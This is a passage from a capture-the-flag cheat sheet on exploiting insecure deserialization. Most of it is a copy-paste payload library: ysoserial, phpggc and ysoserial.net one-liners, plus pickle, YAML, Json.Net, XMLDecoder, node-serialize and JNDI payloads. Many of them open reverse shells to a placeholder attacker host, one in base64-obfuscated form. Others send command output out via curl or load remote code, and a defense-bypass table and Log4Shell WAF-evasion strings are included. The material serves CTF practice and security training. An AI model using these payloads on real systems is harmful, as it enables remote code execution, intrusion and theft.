| **marshalsec**        | JNDI/LDAP/RMI server + SnakeYAML payloads.                       |
| **JNDI-Exploit-Kit**  | LDAP/RMI/HTTP-LDAP attacker server.                              |
| **JNDIExploit**       | All-in-one JNDI server.                                          |
| **Burp Java Deserialization Scanner** | Auto-detect on every request.                  |
| **Burp Hackvertor**   | Encoding helpers.                                                 |
| **PHP-Object-Injection Scanner** | Burp ext.                                              |
| **jwt_tool**          | JWT manipulation.                                                 |
| **PortSwigger Web Security Academy — JWT labs**         | Practice.                            |
| **PortSwigger Web Security Academy — Insecure Deserialization labs** | 10 labs.                    |
| **picklephant**       | Pickle inspection + crafting.                                     |
| **flask-unsign**      | Flask session cookie crack / forge.                              |
| **django-tools**      | Django session decrypt.                                           |
| **rails-cookie-decoder** | Ruby on Rails cookie tool.                                     |
| **viewgen**           | ASP.NET ViewState generator.                                      |
| **decoder.viewstate** (tool) | Decode `__VIEWSTATE`.                                       |
| **PayloadsAllTheThings/Insecure Deserialization** | Reference.                              |
| **HackTricks /pentesting-web/deserialization** | Reference.                                  |

### 20.1 ysoserial one-liners

```bash
java -jar ysoserial.jar URLDNS http://abc.atk.com | base64 -w0
java -jar ysoserial.jar CommonsCollections5 'curl atk.com/?id=$(id|base64 -w0)' | base64 -w0
java -jar ysoserial.jar CommonsCollections6 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9hdGsvOTk5OSAwPiYx}|{base64,-d}|{bash,-i}' | base64 -w0
java -jar ysoserial.jar Spring1 'id'
```

### 20.2 phpggc one-liners

```bash
phpggc -b Monolog/RCE1 system 'id'
phpggc -p phar -pj cat.jpg Monolog/RCE1 system 'id' > shell.phar
phpggc Laravel/RCE9 system 'bash -c "bash -i >& /dev/tcp/atk/9999 0>&1"'
phpggc Symfony/RCE4 system 'cat /flag'
phpggc -l | grep -i RCE          # list gadgets
```

### 20.3 ysoserial.net one-liners

```bash
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "calc"
ysoserial.exe -g TextFormattingRunProperties -f Json.Net -o base64 -c "id"
ysoserial.exe -p ViewState -g TextFormattingRunProperties --validationkey="<hex>" --validationalg="<alg>" -c "id"
```

### 20.4 Pickle one-liner Python

```bash
python3 -c "import pickle, os, base64; print(base64.b64encode(pickle.dumps(type('P',(object,),{'__reduce__':lambda s:(os.system,('id',))})())).decode())"
```

---

## 21. Decision tree (top-down per challenge)

```
Find a blob (cookie / body / header / hidden / upload).
↓
Decode it (base64? url? gzip?).
↓
Magic bytes? → fingerprint format (§1.1)
  ├─ AC ED 00 05         → Java native → §3
  ├─ O:N:"..." / a:N:    → PHP unserialize → §8
  ├─ \x80\x03/04/05      → Python pickle → §9
  ├─ 00 01 00 00 00 FF   → .NET BinaryFormatter → §13
  ├─ 04 08               → Ruby Marshal → §14
  ├─ {"rce":"_$$ND_FUNC$$_..."} → Node serialize → §15
  ├─ YAML text           → SnakeYAML (Java) or PyYAML (Python) → §5 or §10
  ├─ JSON with @type     → Jackson (Java) or Json.Net (.NET) → §6 or §13.4
  └─ <?xml + <java       → XMLDecoder → §4
↓
Run URLDNS / equivalent OOB → confirm deserialization fires
↓
Throw public gadgets (ysoserial / phpggc / ysoserial.net):
  ├─ For each gadget: send → 200/500/timeout?
  ├─ Time-based diff = hit, even on 500.
  └─ Find the one that lands.
↓
None work? → read source → build POP chain
  PHP: grep __destruct, __wakeup, __toString
  Java: grep readObject, readResolve, finalize
  Python: any class with __setstate__ / __reduce__
  Ruby: marshal_load
↓
Got RCE? → reverse shell → flag.
Got file-read only? → read source for SECRET_KEY → forge JWT / cookie → ATO → flag.
Got SSRF? → metadata / internal.
```

---

## 22. Defense → bypass quick map

| Defense                                            | Bypass                                                |
|----------------------------------------------------|-------------------------------------------------------|
| Class allowlist (`ObjectInputFilter`)              | Find gadget whose root is allowlisted but body chains out |
| `safe_load` (PyYAML) / `json.loads`                | Hard stop — pivot to other parsers in app             |
| `BinaryFormatter` deprecated → `DataContractSerializer` | DCS gadgets exist; harder but possible           |
| Type-check (`isinstance(x, Foo)`)                  | Pickle runs before type-check                         |
| Signed blobs (HMAC)                                | Leak secret via XXE/LFI/SSRF/debug-page               |
| `__wakeup` blocked (PHP 7.4)                        | Use `__destruct` chain                                |
| `phar.readonly=1`                                  | Pivot to direct unserialize sink                      |
| Encrypted cookie                                   | Leak key (Laravel APP_KEY, Rails secret_key_base)    |
| Network-isolated (no JNDI)                          | Use in-band gadgets (CommonsCollections w/ Runtime)  |
| WAF inspects raw bytes                              | Base64 + gzip wraps                                   |
| Server runs in sandbox                              | RCE in sandbox is still RCE for the flag             |
| `eval` disabled                                     | Use `assert`/`subprocess`/`os.system`                 |

---

## 23. Payload library (copy-paste, by language)

### 23.1 Java — URLDNS detection

```bash
java -jar ysoserial.jar URLDNS http://abc.atk.com | base64 -w0
```

### 23.2 Java — CommonsCollections5 RCE

```bash
java -jar ysoserial.jar CommonsCollections5 'bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9hdGsvOTk5OSAwPiYx}|{base64,-d}|{bash,-i}' | base64 -w0
```

### 23.3 Java — XMLDecoder RCE

```xml
<?xml version="1.0" encoding="UTF-8"?>
<java version="1.7.0_80" class="java.beans.XMLDecoder">
  <object class="java.lang.ProcessBuilder">
    <array class="java.lang.String" length="3">
      <void index="0"><string>bash</string></void>
      <void index="1"><string>-c</string></void>
      <void index="2"><string>bash -i &gt;&amp; /dev/tcp/ATK/9999 0&gt;&amp;1</string></void>
    </array>
    <void method="start"/>
  </object>
</java>
```

### 23.4 Java — SnakeYAML RCE

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://atk.com:8000/"]
  ]]
]
```

(Host `atk.com:8000` with crafted JAR.)

### 23.5 Java — Jackson Polymorphic

```json
{
  "@type": "com.sun.rowset.JdbcRowSetImpl",
  "dataSourceName": "ldap://atk.com:1389/Exploit",
  "autoCommit": true
}
```

### 23.6 PHP — Monolog/RCE1

```bash
phpggc -b Monolog/RCE1 system 'id'
phpggc -b Monolog/RCE1 system 'bash -c "bash -i >& /dev/tcp/ATK/9999 0>&1"'
```

### 23.7 PHP — phar polyglot

```bash
phpggc -p phar -pj cat.jpg Monolog/RCE1 system 'id' > shell.phar
# upload as shell.jpg
# trigger via any phar:// file-function reaching /uploads/shell.jpg
```

### 23.8 PHP — Laravel cookie RCE

```bash
phpggc Laravel/RCE9 system 'id'
# Encrypt with APP_KEY (leaked)
```

### 23.9 Python — pickle RCE

```python
import pickle, os, base64
class P:
    def __reduce__(self): return (os.system, ('id',))
print(base64.b64encode(pickle.dumps(P())).decode())
```

### 23.10 Python — pickle reverse shell

```python
import pickle, os, base64
class P:
    def __reduce__(self): return (os.system, ('bash -c "bash -i >& /dev/tcp/ATK/9999 0>&1"',))
print(base64.b64encode(pickle.dumps(P())).decode())
```

### 23.11 Python — pickle file read

```python
import pickle, base64
class P:
    def __reduce__(self): return (eval, ("open('/flag').read()",))
print(base64.b64encode(pickle.dumps(P())).decode())
```

### 23.12 Python — PyYAML RCE

```yaml
!!python/object/apply:os.system ["id"]
!!python/object/apply:subprocess.check_output [["id"]]
!!python/object/apply:eval ["__import__('os').popen('id').read()"]
```

### 23.13 Python — jsonpickle

```json
{"py/object": "os.system", "py/newargs": ["id"]}
```

### 23.14 .NET — BinaryFormatter

```bash
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -o base64 -c "powershell -enc <b64>"
```

### 23.15 .NET — Json.Net TypeNameHandling

```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd", "/c id"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System",
    "StartInfo": { "$type": "System.Diagnostics.ProcessStartInfo, System", "FileName": "cmd", "Arguments": "/c id" }
  }
}
```

### 23.16 .NET — ViewState RCE (MAC disabled)

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties --path="/page.aspx" --apppath="/" -c "powershell -enc <b64>"
```

### 23.17 .NET — XAML

```xml
<ResourceDictionary xmlns="http://schemas.microsoft.com/winfx/2006/xaml/presentation"
                    xmlns:x="http://schemas.microsoft.com/winfx/2006/xaml"
                    xmlns:System="clr-namespace:System;assembly=mscorlib"
                    xmlns:Diag="clr-namespace:System.Diagnostics;assembly=system">
  <ObjectDataProvider x:Key="x" ObjectType="{x:Type Diag:Process}" MethodName="Start">
    <ObjectDataProvider.MethodParameters>
      <System:String>cmd</System:String>
      <System:String>/c id</System:String>
    </ObjectDataProvider.MethodParameters>
  </ObjectDataProvider>
</ResourceDictionary>
```

### 23.18 Ruby — Universal Marshal/YAML RCE

```yaml
--- !ruby/hash:ActionController::Routing::RouteSet::NamedRouteCollection
'1':
  !ruby/struct:OpenStruct
  table:
    :defaults: {}
    :required_parts: []
    :parts: []
    :decorated_ast: !ruby/object:RubyVM::AbstractSyntaxTree::Node
      type: :CALL
      str: id
```

(Modern Rails RCE chain. See PayloadsAllTheThings for tested form.)

### 23.19 Node — node-serialize

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id', function(err,stdout){console.log(stdout)})}()"}
```

### 23.20 Node — node-serialize reverse shell

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('bash -c \"bash -i >& /dev/tcp/ATK/9999 0>&1\"', function(){})}()"}
```

### 23.21 JNDI — universal payload

```
${jndi:ldap://atk.com:1389/Exploit}
${jndi:rmi://atk.com:1099/Exploit}
${jndi:dns://atk.com/probe}
```

### 23.22 JNDI WAF bypass

```
${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://atk.com/x}
${${env:NaN:-j}ndi:ldap://atk.com/x}
${jndi:${lower:l}dap://atk.com/x}
${jndi:${upper:l}dap://atk.com/x}
${${::-${::-${::-j}}}ndi:ldap://atk.com/x}
```

### 23.23 Pickle one-liner (no Python)

```
\x80\x03cposix
system
X\x02\x00\x00\x00idq\x00\x85q\x01Rq\x02.
```

Hand-craft when scripting unavailable. base64 it and paste.

---

## 24. Pre-attack recon checklist

1. **Find every blob**: cookies, hidden inputs, headers, body fields, file uploads, URL params.
2. **Decode everything**: base64, URL-decode, gzip.
3. **Magic-byte check** (§1.1) on each.
4. **Identify runtime** via headers/cookies/error format.
5. **Identify the deserializer** specifically (libxml? Jackson? Json.Net? phar?).
6. **Send URLDNS or equivalent** to confirm deserialization fires.
7. **Catalog gadgets available**: read `npm/composer/maven/pip/gem` lock files if exposed → see what versions are installed → pick gadget.
8. **Read source** when available — identify magic-method classes / custom deserializers.
9. **Check ViewState / Rails cookie / Laravel cookie** for signing-key requirement.
10. **Set up listener** (DNS + HTTP + reverse shell) before throwing payload.

---

## 25. One-request fingerprint spray

For an unknown blob, run this script:

```python
import base64, gzip, sys
b = sys.argv[1]
for decode in [bytes.fromhex, base64.urlsafe_b64decode, base64.b64decode, lambda s: bytes.fromhex(s.replace('\\x',''))]:
    try:
        raw = decode(b)
    except: continue
    if raw[:2] == b'\x1f\x8b':                          # gzip
        try: raw = gzip.decompress(raw)
        except: pass
    head = raw[:8].hex()
    if head.startswith('aced0005'):  print('Java')
    elif head.startswith('80'):       print('Python pickle')
    elif raw[:1] == b'O' and b':' in raw[:6]: print('PHP unserialize')
    elif head.startswith('0001000000ff'): print('.NET BinaryFormatter')
    elif head.startswith('0408'):     print('Ruby Marshal')
    elif b'_$$ND_FUNC$$_' in raw:     print('node-serialize')
    elif raw[:5] == b'<?xml': print('XML — XMLDecoder/SoapFormatter?')
    elif raw[:1] in (b'!', b'-', b' ', b'\n'): print('Possibly YAML')
    else: print('unknown:', head)
```

---

## 26. Common gotchas & one-liners

- **ysoserial gadget chains depend on classpath versions**. CommonsCollections5 needs commons-collections 3.1; CommonsCollections6 needs 4.0+. Throw all 7.
- **URLDNS works on any JRE** — use it as a universal deserialization probe.
- **Java SecurityManager and serialFilter**: if blocked, look for endpoints without filter (different `ObjectInputStream` config).
- **PHP phar trigger** doesn't need `unserialize($x)` literal — `file_exists('phar://...')` is enough. Hunt every file-function sink.
- **PHP property-name encoding** matters: protected uses `\0*\0name`, private uses `\0Class\0name`. Get this wrong → object construction silently fails.
- **PHP serialize length must match**: `s:5:"hello"` requires exactly 5 bytes. Off-by-one → unserialize errors.
- **Pickle `__reduce__` returns `(callable, args)`**; can also return `(callable, args, state)` for `__setstate__` chain.
- **Pickle proto 0 is text** — survives lots of filters.
- **.NET ViewState MAC**: if `enableViewStateMac=true`, you need the key. Many CTF apps disable it.
- **.NET Json.Net `TypeNameHandling.Auto`** only fires when source/target type differ. `All` is universally vulnerable.
- **Rails `secret_key_base`**: usually 64-char hex. Leak via XXE / LFI / debug. Then forge.
- **Laravel `APP_KEY`**: 32 random bytes, base64'd. Leak via `.env` / Debug-mode. Then forge cookies.
- **Django pickle session**: deprecated since 1.6 but legacy apps. Get `SECRET_KEY` → forge session.
- **node-serialize**: triggered by `serialize.unserialize(JSON.parse(input))`. Self-invoking function in `_$$ND_FUNC$$_` runs immediately.
- **YAML.load vs safe_load**: ALWAYS test which one the app uses. Search source for "Loader=" arg.
- **Polyglot payloads**: a single blob can be valid Java + valid XML + valid YAML — useful when you don't know the parser.
- **Class allowlists are not real security** if the allowlist class has a `readObject` that calls `Method.invoke()` somewhere.
- **Gzip your payload** when WAF inspects content for "AC ED" — gzip header is `\x1f\x8b` and parser auto-decompresses.
- **For URL-encoded transport**: serialize → base64 → URL-encode. Watch for `+` becoming space and `=` truncation.
- **`Content-Type` matters** for some servers — `application/x-java-serialized-object` for Java, `application/x-php` for PHP. Try both empty and explicit.
- **Read the error message after each throw** — `ClassNotFoundException: foo.bar.Baz` tells you exactly what's missing from the classpath. Pick a different gadget.
- **Spring Boot Actuator `/heapdump`** exposes the JVM heap → you can analyze it offline to find a custom gadget chain.
- **`.NET BinaryFormatter` is deprecated** (.NET 5+) but legacy/CTF apps still expose it.
- **JNDI lookups fail on Java 8u191+** with default settings — but `com.sun.jndi.ldap.object.trustURLCodebase=true` or `trustSerialData=true` re-enables. Common in CTF.
- **MarshalSec needs an inbound port** — if egress is filtered, use OOB DNS instead.
- **PHP `unserialize` swallows class-not-found** silently, returns `__PHP_Incomplete_Class` — chain still proceeds if `__wakeup` was set on the parent.
- **Always print payload size** — many cookies / fields have length limits. Reduce gadget verbosity if needed.

---

## 27. Sources / further reading (keep offline)

- **Chris Frohoff & Gabriel Lawrence, "Marshalling Pickles"** (AppSec 2015) — foundational Java deserialization paper.
- **Sam Thomas, "It's a PHP unserialization vulnerability Jim, but not as we know it"** (BHEU 2018) — phar exploitation.
- **Alvaro Munoz & Oleksandr Mirosh, "Friday the 13th JSON Attacks"** (BHUSA 2017) — Json.Net + JSON.
- **Moritz Bechler — "Java Unmarshaller Security"** — surveys all formats.
- **HackTricks /pentesting-web/deserialization** + sub-pages per language.
- **PayloadsAllTheThings/Insecure Deserialization**.
- **PortSwigger Web Security Academy — Insecure Deserialization** (10 labs across Java + PHP).
- **ysoserial GitHub** — gadget catalog + source.
- **ysoserial.net GitHub**.
- **phpggc GitHub**.
- **marshalsec GitHub + paper**.
- **JNDI-Exploit-Kit / JNDIExploit GitHub**.
- **OWASP Cheat Sheet — Deserialization**.
- **Synacktiv blog** — Java + .NET gadget research.
- **Code White GmbH blog** — modern Java gadgets.
- **NCC Group — "Pivoting from blind SSRF to RCE with HashiCorp Consul"** — pickle RCE.
- **Snyk research** — phpggc updates, lodash/lazy chain research.
- **Trail of Bits — "Python pickle is dangerous"**.
- **PortSwigger Top 10 Web Hacking Techniques** — deserialization gadget research wins yearly.
- **HackTheBox archives** — search "deserialization", "pickle", "phar", "ViewState", "ysoserial".
- **Real-World CTF / DiceCTF / SekaiCTF / N1CTF / 0CTF** writeups featuring deserialization chains.
- **Log4Shell (CVE-2021-44228)** writeups + bypass research (CVE-2021-45046, CVE-2021-45105).
- **Spring4Shell (CVE-2022-22965)** writeups.
- **Text4Shell (CVE-2022-42889)** writeups.
- **Apache Commons Configuration2 RCE** (CVE-2022-33980).

---

**Print this. Drill the §1.1 magic-byte table + §21 decision tree until you can fingerprint a blob in <30 seconds. Hard deserialization CTF = the same ysoserial / phpggc / pickle gadget you already know, behind a class-allowlist or a missing classpath. URLDNS (Java) + Monolog/RCE1 (PHP) + pickle `__reduce__` (Python) + TextFormattingRunProperties (.NET) solve 80% of CTF deserialization.**
